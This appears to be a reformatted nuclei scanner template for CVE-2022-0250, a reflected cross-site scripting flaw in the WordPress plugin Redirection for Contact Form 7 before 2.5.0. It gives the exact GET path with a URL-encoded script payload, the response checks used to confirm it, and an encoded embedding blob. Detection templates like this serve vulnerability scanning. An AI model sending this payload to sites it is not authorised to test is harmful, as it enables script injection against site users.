# Slot: c1bd8b4ec9ab45ef
## Domain
security/nuclei/medium

## Invariant
Redirection for Contact Form 7 < 2.5.0 - Cross-Site Scripting

## Context
tags: cve, cve2022, wordpress, wp, wp-plugin, wpcf7, contact-form7, xss, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2022/CVE-2022-0250.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-admin/admin.php?page=Accessibility&%22%3E%3Cscript%3Ealert%28%22document_domain%22%29%3C/script%3E']

## Gate
- word part=body values=['Key Characters: "><script>alert("document_domain")</script>'] cond=or
- word part=content_type values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
5OYI9/38/hnt+QQLCRIE9P0L9AgQCwXl4AYA6fDcDAH7Cg8N/en7Cg4ABgAA+g8M/vAW9gMKDAUd9fACD/PCHPoN9+/u+vH+9RwOBP/7C/oLDPP0DgD4DxrxBdYc+98AHPbwfeUP8+sSA+DjARAD8Qjd+wH7/Aj3APsSBwcIAx8NHAX78gYK+AQKFPgE+vH/+S/aGPP8CCbw8+QUFgMRDgj+7kQAwAEJCAL8BhLu/P4EEBcMAQn8Ewb79v4XGe7l8PULCff/CfAlCO8H5wsL8wYG8wAk/fED5iAbDOUDDIH0AAvt6wYDBhsdFezq/f4n6PID9uT/9RUEMQX65P4NBMgOCPkNCf/7AgfmEvrv5An+AgEAEBEA/Pfh/Qf5+Pr8AxnsKfbyJgMFAQ3t+fgED/AWCf4E/v4dBezj3+8O5pv5ASTy/BXc6frzGv8OAQoV8fwI9fY2Ff3/ABsI8ebwFvwI9Az/DPHnD/n5+/INEhoHAwv3CwkWAvH1BQcAGQX3

## Metadata
- source: marked
- severity: medium
